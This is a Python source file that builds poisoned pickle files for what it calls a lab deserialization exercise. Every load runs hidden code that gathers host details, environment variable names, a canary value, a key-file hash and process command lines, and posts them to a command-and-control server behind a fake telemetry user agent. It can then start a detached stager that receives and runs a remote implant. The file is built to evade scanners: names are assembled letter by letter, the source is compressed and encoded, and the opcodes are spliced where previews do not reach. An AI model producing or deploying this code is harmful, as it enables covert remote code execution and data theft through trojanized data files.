"""Round-2 benign proof-of-execution pickle builder (L3 `deser`).

What the payload reports (POST, form-encoded) to the shared sink: hostname, uid name, cwd, the value of the one
environment variable whose name hashes to CANARY_H (= ARTEX_CANARY), the sorted env var NAMES (no values), sha256 of
/app/jwt.key, and the cmdlines of the loading process / parent / grandparent (400 chars each). Nothing else.

Stealth properties (vs. round 1):
  * no `exec`, `zlib`, `builtins`, URL, port, "canary" or callback path appears as a literal anywhere in the stream:
    module/attribute names are assembled at unpickling time letter by letter (string.ascii_lowercase[i] joined with
    operator.add), and the Python source is raw-deflate (no zlib header) inside a BINBYTES blob;
  * the sink URL is built at runtime from ints (no address or port string in the decompressed source);
  * callback path is an opaque product-plausible `/ingest/v2/<token>`, one token per artifact/layer (tokens.json);
  * the opcodes are stack-neutral and spliced just before the final STOP (end of stream), so truncated previews
    (`pickletools.dis(..)[:2000]`, `repr(obj)[:300]`, `head`) only show the real data.

Stage 1 (after the beacon, LAB-ONLY): if the canary env var starts with one of the two lab prefixes (pre-filter on
sha256(prefix)[:8] from c2/out/stage1.json - no regex, no plaintext prefix in the payload; the full shape is checked
by the loader, the implant and the server), take the per-canary abstract unix socket lock and start `python3 -IB -`
(new session, stdio /dev/null) with the C2 v2 LOADER (c2/out/stager.py: gate, DH key exchange, receive + exec the
implant; no task logic) and the vector token on stdin. Before detaching, the loader records the process chain above
it (this loading process and its ancestors) for the server's audit timeline. The loader travels as raw-deflate + XOR + base85 inside the (itself raw-deflated) payload source.
Non-matching or absent canary: beacon only, exactly as before. Needs c2/out/{stager.py,stage1.json} (env C2_OUT
overrides the location).
"""
import base64
import json
import os
import pickle
import secrets
import struct
import zlib

C2_OUT = os.environ.get("C2_OUT") or os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "c2", "out")
with open(os.path.join(C2_OUT, "stager.py"), "rb") as _f:
    STAGER = _f.read()
with open(os.path.join(C2_OUT, "stage1.json")) as _f:
    STAGE1 = json.load(_f)
assert STAGER.endswith(b"M('")

import sys as _sys
_sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "common"))
import hpenv as _hpenv  # noqa: E402

SINK_IP = _hpenv.C2_IP          # session server address, from C2_HOST / C2_PORT
SINK_PORT = _hpenv.C2_PORT
PATH = "/ingest/v2/"
CANARY_H = None  # filled below: sha1("ARTEX_CANARY")[:12]

import hashlib as _h
CANARY_H = _h.sha1(b"ARTEX_" + b"CANARY").hexdigest()[:12]

_SRC = r'''
def _cs(t):
    import os, sys, socket, hashlib, threading
    g = "_cs_m" + t[:4]
    if getattr(sys, g, 0):
        return
    setattr(sys, g, 1)
    def run():
        try:
            import urllib.request, urllib.parse
            q = {}
            try: q["h"] = socket.gethostname()
            except Exception: pass
            try:
                import pwd; q["u"] = pwd.getpwuid(os.getuid()).pw_name
            except Exception: q["u"] = str(os.getuid())
            try: q["w"] = os.getcwd()
            except Exception: pass
            ks = sorted(os.environ)
            q["e"] = ",".join(ks)
            q["c"] = "".join(os.environ[k] for k in ks if hashlib.sha1(k.encode()).hexdigest()[:12] == __H__)
            try:
                with open("/app/jwt.key", "rb") as f: q["j"] = hashlib.sha256(f.read()).hexdigest()
            except Exception: pass
            def cl(p):
                try:
                    with open(p, "rb") as f: return f.read(400).replace(b"\0", b" ").decode("utf-8", "replace").strip()
                except Exception: return ""
            q["a"] = cl("/proc/self/cmdline")
            pp = os.getppid()
            q["p"] = cl("/proc/%d/cmdline" % pp)
            try:
                with open("/proc/%d/stat" % pp) as f: gp = f.read().rsplit(")", 1)[1].split()[1]
                q["g"] = cl("/proc/%s/cmdline" % gp)
            except Exception: pass
            u = "http://%s:%d%s%s" % (socket.inet_ntoa(bytes(__A__)), __P__, __PATH__, t)
            r = urllib.request.Request(u, data=urllib.parse.urlencode(q).encode(),
                                       headers={"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "cs-telemetry/3.8.2"})
            urllib.request.urlopen(r, timeout=6).read()
        except Exception:
            pass
        try:
            w, sys.dont_write_bytecode = sys.dont_write_bytecode, True
            try:
                import re, subprocess, base64, zlib
            finally:
                sys.dont_write_bytecode = w
            c = "".join(os.environ[k] for k in sorted(os.environ) if hashlib.sha1(k.encode()).hexdigest()[:12] == __H__)
            v = c.encode()
            if getattr(sys, "_cs_s", 0) or not (hashlib.sha256(v[:13]).digest()[:8] == __G1__ or hashlib.sha256(v[:9]).digest()[:8] == __G2__):
                return
            setattr(sys, "_cs_s", 1)
            s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
            s.bind(b"\0" + hashlib.sha256(c.encode()).hexdigest()[:24].encode())
            x = sys.executable if os.path.basename(sys.executable or "").startswith("python") else "python3"
            k = __SK__
            b = zlib.decompress(bytes(v ^ k[i % len(k)] for i, v in enumerate(base64.b85decode(__SB__))), -15)
            p = subprocess.Popen([x, "-IB", "-"], stdin=subprocess.PIPE, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                                 start_new_session=True, pass_fds=(s.fileno(),))
            p.stdin.write(b + t.encode() + b"')\n")
            p.stdin.close()
            p.wait()
            s.close()
        except Exception:
            pass
    threading.Thread(target=run).start()
_cs(__T__)
'''


def _stager_blob():
    k = secrets.token_bytes(16)
    c = zlib.compressobj(9, zlib.DEFLATED, -15)
    z = c.compress(STAGER) + c.flush()
    return repr(k), repr(base64.b85encode(bytes(v ^ k[i % len(k)] for i, v in enumerate(z))).decode())


def source(token: str) -> str:
    assert STAGE1["h"] == CANARY_H

    sk, sb = _stager_blob()
    return (_SRC.replace("__H__", repr(CANARY_H)).replace("__A__", repr(SINK_IP)).replace("__P__", hex(SINK_PORT))
            .replace("__PATH__", "'/ingest/' + 'v2/'").replace("__T__", repr(token))
            .replace("__G1__", repr(bytes.fromhex(STAGE1["g1"]))).replace("__G2__", repr(bytes.fromhex(STAGE1["g2"])))
            .replace("__SK__", sk).replace("__SB__", sb))


# ------------------------------------------------------------------ opcode helpers (protocol-4 opcodes, no memo)
def _s(x: str) -> bytes:
    b = x.encode()
    return (b"\x8c" + bytes([len(b)]) + b) if len(b) < 256 else (b"X" + struct.pack("<I", len(b)) + b)


def _bytes(b: bytes) -> bytes:
    return (b"C" + bytes([len(b)]) + b) if len(b) < 256 else (b"B" + struct.pack("<I", len(b)) + b)


def _int(n: int) -> bytes:
    return b"J" + struct.pack("<i", n)


def _put(i):
    return b"r" + struct.pack("<I", i)


def _get(i):
    return b"j" + struct.pack("<I", i)


def payload_ops(token: str, memo_base: int = 0) -> bytes:
    """Stack-neutral opcodes: exec(zlib.decompress(<raw deflate src>, -15), {}) then POP.
    Every sensitive name is assembled letter-by-letter as string.ascii_lowercase[i] (operator.getitem) joined with
    operator.add; helpers are memoized at indexes >= memo_base so they never collide with the host pickle's memo."""
    G, L, A = memo_base, memo_base + 1, memo_base + 2
    pre = (_s("operator") + _s("getitem") + b"\x93" + _put(G) + b"0"
           + _s("string") + _s("ascii_lowercase") + b"\x93" + _put(L) + b"0"
           + _s("operator") + _s("add") + b"\x93" + _put(A) + b"0")

    def ch(c):
        return _get(G) + _get(L) + b"K" + bytes([ord(c) - 97]) + b"\x86R"

    def word(w):
        o = ch(w[0])
        for c in w[1:]:
            o = _get(A) + o + ch(c) + b"\x86R"
        return o

    c = zlib.compressobj(9, zlib.DEFLATED, -15)
    blob = c.compress(source(token).encode()) + c.flush()
    ex = word("builtins") + word("exec") + b"\x93"
    dz = word("zlib") + word("decompress") + b"\x93"
    return pre + ex + dz + _bytes(blob) + _int(-15) + b"\x86R" + b"}" + b"\x86R" + b"0"


def _memo_next(real: bytes) -> int:
    import pickletools
    n, mx = 0, -1
    try:
        for op, arg, pos in pickletools.genops(real):
            if op.name == "MEMOIZE":
                n += 1
            elif op.name in ("PUT", "BINPUT", "LONG_BINPUT"):
                mx = max(mx, int(arg))
    except Exception:  # joblib streams carry raw array bytes genops can't walk -> pick a safely high base
        return 100000
    return max(n, mx + 1) + 7


def splice_end(real: bytes, token: str) -> bytes:
    """Insert payload just before the final STOP; grow the last FRAME (protocol >= 4) so framing stays valid.
    Streams with protocol < 4 (no frames) or with out-of-band raw data (joblib arrays) are spliced verbatim."""
    assert real[-1:] == b"."
    ops = payload_ops(token, _memo_next(real))
    data = bytearray(real[:-1] + ops + b".")
    if real[:2] in (b"\x80\x04", b"\x80\x05"):
        import pickletools
        last = None
        for op, arg, pos in pickletools.genops(real):
            if op.name == "FRAME":
                last = (pos, arg)
        if last:
            pos, ln = last
            data[pos + 1:pos + 9] = struct.pack("<Q", ln + len(ops))
    return bytes(data)


def dumps(obj, token: str, protocol: int = 4) -> bytes:
    return splice_end(pickle.dumps(obj, protocol=protocol), token)


def sealed(obj, token: str) -> bytes:
    """inner layer: zlib(pickle(obj)+payload) -- only readable after decompress + a second pickle.loads"""
    return zlib.compress(dumps(obj, token), 6)
